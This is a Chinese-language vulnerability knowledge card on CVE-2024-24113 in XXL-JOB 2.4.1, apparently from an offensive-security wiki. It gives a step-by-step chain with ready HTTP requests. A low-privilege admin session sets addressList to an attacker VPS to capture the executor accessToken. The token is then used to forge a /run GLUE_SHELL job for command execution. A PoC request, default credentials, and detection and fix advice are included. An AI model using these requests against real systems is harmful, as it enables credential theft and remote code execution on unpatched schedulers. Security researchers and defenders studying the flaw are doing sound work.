---
id: web-java-component-xxl-job-admin-addresslist-ssrf-token-theft-rce
title: XXL-JOB 2.4.1 CVE-2024-24113：后台 jobinfo/trigger 的 addressList 未校验造成 SSRF 窃取 accessToken，再伪造 /run 触发执行器 RCE
type: scenario
domain: web
path: web/java/component
technique: xxl-job-addresslist-ssrf-token-theft
tags:
- java
- xxl-job
- ssrf
- access-token
- rce
- cve-2024-24113
- code-audit
- scheduler
cve:
- CVE-2024-24113
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: xxl-job 2.4.1
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:20:56+08:00'
  notes: 已对照原文全文与全部 10 张图核对：jobinfo/trigger addressList 覆盖、runExecutor 发请求、/run 携带 XXL-JOB-ACCESS-TOKEN 均得图证；affected_versions 依标题显式版本规范为 xxl-job 2.4.1；无来源泄漏；下游 /run GLUE 与既有卡一致仅引用
url: /docs/web/java/component/web-java-component-xxl-job-admin-addresslist-ssrf-token-theft-rce/
draft: false
kb_aliases:
- CVE-2024-24113
- xxl-job SSRF
- addressList SSRF
- xxl-job accessToken 窃取
- jobinfo/trigger 任意地址
- xxl-job RCE 链
---

## 一句话结论

XXL-JOB 2.4.1 后台 `/xxl-job-admin/jobinfo/trigger` 的 `addressList` 参数在 `XxlJobTrigger` 中直接覆盖执行器地址且全程无校验，`processTrigger → runExecutor` 会把带 `accessToken` 的执行器请求发往攻击者指定的任意地址；攻击者收到该凭证后即可伪造成调度中心，向执行器 `/run` 提交 GLUE 脚本任务，由 `ScriptJobHandler` 落盘并执行任意命令（CVE-2024-24113）。

## 原理

- **accessToken 的作用**：XXL-JOB 调度中心（Admin）与执行器（Executor）之间的通信凭证；执行器侧 `ExecutorBizImpl.process(HttpMethod, uri, requestData, accessTokenReq)` 先比较 `accessToken.equals(accessTokenReq)`，一致才按 `uri` 分发 `/beat`、`/run`、`/kill`、`/log` 等业务逻辑（`xxl-job-core`）。拿到 token 即可冒充调度中心。
- **/run 为何能命令执行**：`/run` 反序列化 `TriggerParam` → `ExecutorBizImpl.run` → 依据 `glueType` 进入 `ScriptJobHandler`：脚本类 glueType 取 `glueType.getCmd()` 与 `gluesource`，用 `jobId_glueUpdatetime+suffix` 生成脚本文件路径，文件不存在时 `ScriptUtil.markScriptFile` 落盘，随后执行该脚本——`gluesource` 完全由请求方提供，等价于任意命令执行（该 RCE 环节与既有卡 `web-java-component-xxl-job-executor-run-default-token-rce`、`web-java-component-xxl-job-executor-unauth-run-glue-rce` 一致）。
- **SSRF 与 token 泄露路径**：
  - `JobInfoController#triggerJob` 接收 `id`、`executorParam`、`addressList`，先取 `LoginService.LOGIN_IDENTITY_KEY` 对应的登录用户（Tomcat `RequestFacade#getAttribute → Request#getAttribute` 返回用户对象，即"已登录"校验）；
  - `XxlJobServiceImpl.trigger`（鉴权）→ `JobTriggerPoolHelper.trigger` → `XxlJobTrigger`：在设置 `TriggerParam` 后，**用请求传入的 `addressList` 覆盖原执行器地址**（图08）；
  - `processTrigger` 组装触发参数后调用 `runExecutor(triggerParam, address)`，由 admin 向该地址发送 HTTP 请求，执行器通信请求头携带 `accessToken`——地址未做任何校验/白名单（注释明言"到目前为止，所有代码都没有对我们输入的地址进行校验与核查"），于是攻击者服务器直接收到 token（图10）。
- **为什么构成完整链**：SSRF 提供了"把 admin 的凭证寄给攻击者"的能力，而执行器端只认 token 不认来源；两者结合即"低权限后台用户 → 窃取调度凭证 → 执行器任意命令"。攻击者无需知道 accessToken 原值，也无需攻破执行器网络。
- **权限影响**：初始请求需要一个有效的后台登录会话（原文使用普通用户 test 的 `XXL_JOB_LOGIN_IDENTITY`，role=0/permission=2），能触发自己有权触发的任务即可；CVE-2024-24113 属于低权限用户提权到执行器 RCE。

## 触发条件

- 目标为 XXL-JOB 2.4.1（原文分析版本；标题即 CVE-2024-24113）；
- 攻击者持有后台登录会话（任意可访问 `/jobinfo/trigger` 并触发目标任务的账号），CSRF 头/会话按目标要求携带；
- `xxl-job-admin` 可出网访问攻击者地址（或可被 SSRF 指到的内网地址）；
- 执行器网络可达且使用与 admin 相同的 accessToken（默认部署即如此）；后续 `/run` 请求能到达 executor（9999 等端口）。

## 利用步骤

1. 登录 xxl-job-admin（默认 admin/123456 或低权限账号），在任务列表找到可触发的任务 id（如 3），抓取 `POST /xxl-job-admin/jobinfo/trigger` 请求。
2. 在攻击者 VPS 监听端口，替换请求中的 `addressList` 为 `http://vps:port`：
   ```http
   POST /xxl-job-admin/jobinfo/trigger HTTP/1.1
   Host: target:8080
   Cookie: XXL_JOB_LOGIN_IDENTITY=<登录态>
   Content-Type: application/x-www-form-urlencoded; charset=UTF-8

   id=3&executorParam=1&addressList=http://vps:8080
   ```
3. VPS 收到 admin 发来的执行器请求，从请求头（`XXL-JOB-ACCESS-TOKEN`）取出 accessToken。
4. 以该 token 伪造调度中心，向执行器 `/run` 提交 GLUE 任务：
   ```http
   POST /run HTTP/1.1
   Host: executor:9999
   XXL-JOB-ACCESS-TOKEN: <窃取的 token>
   Content-Type: application/json

   {"jobId":1,"executorHandler":"demoJobHandler","glueType":"GLUE_SHELL","glueSource":"id","glueUpdatetime":<ts>,"logId":1,"logDateTime":<ts>,"executorParams":""}
   ```
5. `ScriptJobHandler` 落盘并执行 `gluesource`，得到命令执行（反弹 shell/写文件按授权范围验证）。

## PoC

```http
POST /xxl-job-admin/jobinfo/trigger HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: XXL_JOB_LOGIN_IDENTITY=7b226964223a322c22757365726e616d65223a2274657374222c...（test 用户）
X-Requested-With: XMLHttpRequest

id=3&executorParam=1&addressList=http://vps:端口
```

原文实测：admin 向 vps 发起请求，请求中包含进行 RCE 所需的 `accessToken`（图10）。后续以该 token 调 executor `/run` 的 GLUE 执行与既有卡一致，原文未重复演示。

## 变体与关联

- 变体：`addressList` 可指向内网地址做纯 SSRF（探测/打内网服务）；若 admin 与 executor 通信走 HTTP 且 token 在头中，还可结合 DNSLog 确认出网。
- 关联：`web-java-component-xxl-job-executor-run-default-token-rce`（默认 token/2.1.2 Hessian）、`web-java-component-xxl-job-executor-unauth-run-glue-rce`（9999 未授权直接 /run）、`web-java-component-xxl-job-admin-default-password-glue-task-rce`（默认口令直接建 GLUE 任务）、`web-java-component-xxl-job-cve-2024-42681-childjob-authorization-bypass`（另一条低权限后台越权链）；本卡是 CVE-2024-24113 的 SSRF→token 窃取前置。
- 边界：需要有效后台会话与可触发任务；admin 出网被防火墙限制时 SSRF 失败；executor 若更换了独立 accessToken 或禁用 /run，则 token 复用失败。

## 检测与防御

- 修复：升级 XXL-JOB（CVE-2024-24113 修复版本），对 `addressList` 做白名单/格式校验，禁止用户指定执行器地址；不要用用户输入覆盖路由结果。
- 凭证：为 admin↔executor 配置强随机 accessToken 并定期轮换；执行器端口不对不可信网络开放；executor 侧限制来源 IP。
- 权限：后台账号最小权限，`jobinfo/trigger` 的操作审计；限制 admin 服务器 egress（只允许访问注册执行器网段）。
- 检测：`/jobinfo/trigger` 请求中 `addressList` 指向外部/陌生地址；admin 出现向非注册执行器地址的出站 HTTP；执行器日志出现非法来源的 `/run` 与 GLUE 脚本落盘（gluesource 内容可疑）。
